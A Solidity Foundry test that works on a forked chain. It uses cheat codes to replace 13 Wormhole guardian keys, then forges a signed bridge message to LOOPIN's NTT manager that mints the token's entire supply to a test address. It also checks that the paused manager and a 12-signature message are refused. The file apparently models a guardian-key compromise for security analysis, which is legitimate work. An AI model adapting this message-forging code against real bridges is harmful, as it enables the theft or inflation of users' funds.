// SPDX-License-Identifier: MIT
pragma solidity ^0.8.4;
interface Vm8 { function createSelectFork(string calldata, uint256) external returns (uint256); function envString(string calldata) external returns (string memory); function prank(address) external; function store(address, bytes32, bytes32) external; function load(address, bytes32) external view returns (bytes32); function sign(uint256, bytes32) external returns (uint8, bytes32, bytes32); function addr(uint256) external returns (address); function warp(uint256) external; }
interface T8 { function balanceOf(address) external view returns (uint256); function totalSupply() external view returns (uint256); function decimals() external view returns (uint8); }
struct GS { address[] keys; uint32 expirationTime; }
interface Wh { function getCurrentGuardianSetIndex() external view returns (uint32); function getGuardianSet(uint32) external view returns (GS memory); }
interface Tr { function receiveMessage(bytes calldata) external; function getWormholePeer(uint16) external view returns (bytes32); }
interface Nm { function getPeer(uint16) external view returns (bytes32, uint8); function unpause() external; function owner() external view returns (address); function completeInboundQueuedTransfer(bytes32) external; function token() external view returns (address); }

// A forged Wormhole message to LOOPIN's NTT manager. The test keys take the place of the first 13 of the 19 keys of the
// current guardian set (in the core bridge's storage); every contract runs its own code. The manager is paused at the block,
// so the second test has its owner unpause it first.
contract MintersBelow8 {
    Vm8 constant vm = Vm8(address(uint160(uint256(keccak256("hevm cheat code")))));
    event log(string); event log_named_uint(string, uint256); event log_named_bytes32(string, bytes32);
    address constant ME = address(0xC0FFEE77);
    Wh constant WH = Wh(0x98f3c9e6E3fAce36bAAd05FE09d375Ef1464288B);
    Nm constant NM = Nm(0x6bE6CC3825f29EbBD014487B30512984b2C0cDf3);
    Tr constant TR = Tr(0x42e3ec587dE57b2b28C054DF785a863E3A1b55CF);
    uint16 constant SOL = 1;
    function setUp() public { vm.createSelectFork(vm.envString("RPC"), 26738500); }
    function k(uint256 i) internal pure returns (uint256) { return uint256(keccak256(abi.encode("pq guardian", i))); }
    uint64 seq = 0x7071;

    function forgeGuardians(uint256 n) internal { uint32 idx = WH.getCurrentGuardianSetIndex(); bytes32 base = keccak256(abi.encode(uint256(idx), uint256(2)));
        require(uint256(vm.load(address(WH), base)) == 19, "guardian set layout"); bytes32 data = keccak256(abi.encode(base));
        for (uint256 i; i < n; i++) vm.store(address(WH), bytes32(uint256(data) + i), bytes32(uint256(uint160(vm.addr(k(i))))));
        address[] memory g = WH.getGuardianSet(idx).keys; for (uint256 i; i < n; i++) require(g[i] == vm.addr(k(i)), "store");
        emit log_named_uint("guardian keys replaced", n); }
    function nttPayload(uint256 amount) internal view returns (bytes memory) {
        uint64 a = uint64(amount / 1e10); (bytes32 srcMgr,) = NM.getPeer(SOL);
        bytes memory ntt = abi.encodePacked(bytes4(0x994E5454), uint8(8), a, bytes32(uint256(0x50c)), bytes32(uint256(uint160(ME))), uint16(2));
        bytes memory mm = abi.encodePacked(keccak256(abi.encode("pq ntt", seq)), bytes32(uint256(0x5e0)), uint16(ntt.length), ntt);
        return abi.encodePacked(bytes4(0x9945FF10), srcMgr, bytes32(uint256(uint160(address(NM)))), uint16(mm.length), mm, uint16(0));
    }
    function vaa(bytes memory payload, uint256 nsig) internal returns (bytes memory) {
        seq++; bytes memory body = abi.encodePacked(uint32(block.timestamp), uint32(0), SOL, TR.getWormholePeer(SOL), seq, uint8(1), payload);
        bytes32 h = keccak256(abi.encodePacked(keccak256(body))); bytes memory sigs;
        for (uint256 i; i < nsig; i++) { (uint8 v, bytes32 r, bytes32 s) = vm.sign(k(i), h); sigs = abi.encodePacked(sigs, uint8(i), r, s, v - 27); }
        return abi.encodePacked(uint8(1), WH.getCurrentGuardianSetIndex(), uint8(nsig), sigs, body);
    }
    function digestOf(bytes memory payload) internal pure returns (bytes32) {
        // the manager message sits after prefix (4), source (32), recipient (32) and its length (2)
        uint256 len = (uint256(uint8(payload[68])) << 8) | uint8(payload[69]); bytes memory mm = new bytes(len); for (uint256 i; i < len; i++) mm[i] = payload[70 + i];
        return keccak256(abi.encodePacked(SOL, mm));
    }
    function test_6be6cc38_paused() public { forgeGuardians(13); uint256 s = T8(NM.token()).totalSupply();
        (bool ok,) = address(TR).call(abi.encodeCall(Tr.receiveMessage, (vaa(nttPayload(s), 13)))); require(!ok, "paused manager took a message"); emit log("paused at the block: a forged message is refused"); }
    function test_6be6cc38_unpaused() public { T8 t = T8(NM.token()); uint256 s = t.totalSupply(); emit log_named_uint("supply, whole tokens", s / 1e18);
        vm.prank(NM.owner()); NM.unpause(); emit log("the owner unpauses the manager"); forgeGuardians(13);
        (bool ok,) = address(TR).call(abi.encodeCall(Tr.receiveMessage, (vaa(nttPayload(s), 12)))); require(!ok, "12 signatures passed"); emit log("12 signatures: refused");
        bytes memory p = nttPayload(s); uint256 b = t.balanceOf(ME); TR.receiveMessage(vaa(p, 13));
        emit log_named_uint("paid at once, whole tokens", (t.balanceOf(ME) - b) / 1e18);
        vm.warp(block.timestamp + 1 days + 1); NM.completeInboundQueuedTransfer(digestOf(p));
        uint256 got = t.balanceOf(ME) - b; emit log_named_uint("RAW GOT after a day", got); require(got > 0, "nothing minted");
        emit log_named_uint("supply now, whole tokens", t.totalSupply() / 1e18); }
}
